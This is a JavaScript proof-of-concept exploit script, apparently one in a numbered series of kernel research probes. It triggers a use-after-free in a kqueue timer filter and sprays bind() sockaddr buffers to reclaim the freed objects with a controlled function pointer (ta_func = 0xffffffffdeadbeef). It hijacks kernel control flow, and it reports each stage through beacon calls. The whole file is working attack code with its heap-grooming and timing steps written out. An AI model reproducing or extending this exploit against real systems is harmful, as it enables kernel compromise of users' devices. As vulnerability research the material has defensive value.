// probe373 — EVFILT -15 UAF -> controlled ta_func canary.
//
// probe372 proved the burst/close leaves stale expiry tasks queued for ms and
// that they execute against reclaimed objects. Here, immediately after the
// close, we reclaim the freed 0x68 hooks with bind()'s getsockaddr chunk
// (malloc(128)+copyin before in_bind rejects), filling:
//     +0x58 ta_func    = 0xffffffffdeadbeef
//     +0x60 ta_context = 0
// If the worker reads ta_func/ta_context from the reclaimed hook before the
// call (CFI is advisory on this image), the kernel jumps to deadbeef -> panic
// with that RIP. A different fault means the list link was used first.
//
// R0  kqueue A, kqueue C, socket(AF_INET,DGRAM)
// R1  calibrate a = per-knote attach cost on kqA, then close kqA
// R2  arm K aligned -15 timers on kqC, close kqC, 16 deadbeef bind reclaims
// R3  16 more bind reclaims, nanosleep(20ms) to let the worker drain
// R4  finish
const SYS = { kqueue: 362, kevent: 363, close: 6, clock_gettime: 232, socket: 97, bind: 104, nanosleep: 240 };
const CLOCK_MONOTONIC = 4;
const K = 1200, BASE_NS = 100000, CAL_NS = 200000, NB = 16;
let ch = 0, tsArr = 0, sa = 0, tsSleep = 0, clk0 = 0, clk1 = 0;
let kqA = -1, kqC = -1, sock = -1;
let calArm = -2, calCls = -2, aNs = 1000, calOk = -1;
let armA = -2, clsA = -2, bind0 = -2, e2 = -1, bind1 = -2, e3 = -1;
function frac64(ns) {
  const n = BigInt(Math.max(1, Math.round(ns)));
  return (n << 64n) / 1000000000n;
}
function setTs(addr, sec, frac) { write64(addr, BigInt(sec)); write64(addr + 8, frac); }
function fillkev(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, 0x0011fff1); // filter -15, EV_ADD|EV_ONESHOT
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function buildFake() {
  for (let i = 0; i < 128; i++) write8(sa + i, 0);
  write8(sa + 0, 128);      // sa_len (in_bind rejects, but getsockaddr copied)
  write8(sa + 1, 2);        // AF_INET
  write64(sa + 0x58, 0xffffffffdeadbeefn); // ta_func
  write64(sa + 0x60, 0n);                  // ta_context
}
function bindPlan(t) {
  const out = [];
  for (let i = 0; i < NB; i++) out.push({ rax: SYS.bind, address: t.syscall_wrapper, args: [sock, sa, 128], tag: 'bind' + i });
  return out;
}
function poc_prepare() {
  ch = malloc(K * 0x20);
  tsArr = malloc(K * 16);
  sa = malloc(128);
  tsSleep = malloc(16);
  clk0 = malloc(16); clk1 = malloc(16);
  write64(tsSleep, 0n); write64(tsSleep + 8, 20000000n); // nanosleep {0, 20ms}
  globalThis.POC_ROUNDS = 5;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqueueA' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqueueC' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [2, 2, 0], tag: 'sock' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    for (let i = 0; i < K; i++) setTs(tsArr + i * 16, 0, frac64(CAL_NS));
    fillkev(ch, K, 0x1000, 0);
    for (let i = 0; i < K; i++) write64(ch + i * 0x20 + 0x10, tsArr + i * 16);
    return [
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk0], tag: 'clk0' },
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqA, ch, K, 0, 0, 0], tag: 'calArm' },
      { rax: SYS.clock_gettime, address: t.syscall_wrapper, args: [CLOCK_MONOTONIC, clk1], tag: 'clk1' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqA], tag: 'calClose' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  if (R === 2) {
    const a = Math.max(1, Math.round(aNs));
    for (let i = 0; i < K; i++) {
      let d = BASE_NS + (K - 1 - i) * a;
      if (d > 900000000) d = 900000000;
      setTs(tsArr + i * 16, 0, frac64(d));
    }
    for (let i = 0; i < K; i++) {
      const b = ch + i * 0x20;
      write64(b, BigInt(0x1000 + i) & 0x7fffffffn);
      write32(b + 8, 0x0011fff1);
      write32(b + 0xc, 0);
      write64(b + 0x10, tsArr + i * 16);
      write64(b + 0x18, 0n);
    }
    buildFake();
    const plan = [
      { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqC, ch, K, 0, 0, 0], tag: 'armA' },
      { rax: SYS.close, address: t.syscall_wrapper, args: [kqC], tag: 'closeA' }];
    for (const c of bindPlan(t)) plan.push(c);
    plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return plan;
  }
  if (R === 3) {
    buildFake();
    const plan = bindPlan(t);
    plan.push({ rax: SYS.nanosleep, address: t.syscall_wrapper, args: [tsSleep, 0], tag: 'sleep' });
    plan.push({ address: t.errno_fn, args: [], tag: 'errno' });
    return plan;
  }
  return [{ address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => { try { return read_uint32(read_memory(Number(BigInt.asUintN(64, p)), 4, 'e'), 0); } catch (x) { return -1; } };
  if (R === 0) { kqA = num(v[1]); kqC = num(v[2]); sock = num(v[3]); return false; }
  if (R === 1) {
    calArm = num(v[2]); calCls = num(v[4]);
    try {
      const s0 = Number(BigInt.asUintN(64, read64(clk0)));
      const n0 = Number(BigInt.asUintN(64, read64(clk0 + 8)));
      const s1 = Number(BigInt.asUintN(64, read64(clk1)));
      const n1 = Number(BigInt.asUintN(64, read64(clk1 + 8)));
      const dt = (s1 - s0) * 1e9 + (n1 - n0);
      if (dt > 0 && dt < 1e9) { aNs = dt / K; calOk = 1; } else { calOk = 0; }
    } catch (x) { calOk = -1; }
    beacon('P373CAL', `arm=${calArm}|close=${calCls}|ok=${calOk}|a=${aNs.toFixed(2)}ns`);
    return false;
  }
  if (R === 2) {
    armA = num(v[1]); clsA = num(v[2]); bind0 = num(v[3]);
    const ep = v[3 + NB]; if (ep !== null && ep !== undefined) e2 = errnoAt(ep);
    beacon('P373B', `kq=${kqA},${kqC}|sock=${sock}|arm=${armA}|close=${clsA}|bind0=${bind0}|errno=${e2}`);
    return false;
  }
  if (R === 3) {
    bind1 = num(v[1]);
    const ep = v[2 + NB]; if (ep !== null && ep !== undefined) e3 = errnoAt(ep);
    beacon('P373C', `bind1=${bind1}|errno=${e3}`);
    return false;
  }
  return false;
}
function poc_finish() {
  beacon('P373', `kq=${kqA},${kqC}|cal=${calArm},${calCls},${calOk}|a=${aNs.toFixed(1)}ns|arm=${armA},${clsA}|bind=${bind0},${bind1}|e=${e2},${e3}`);
}
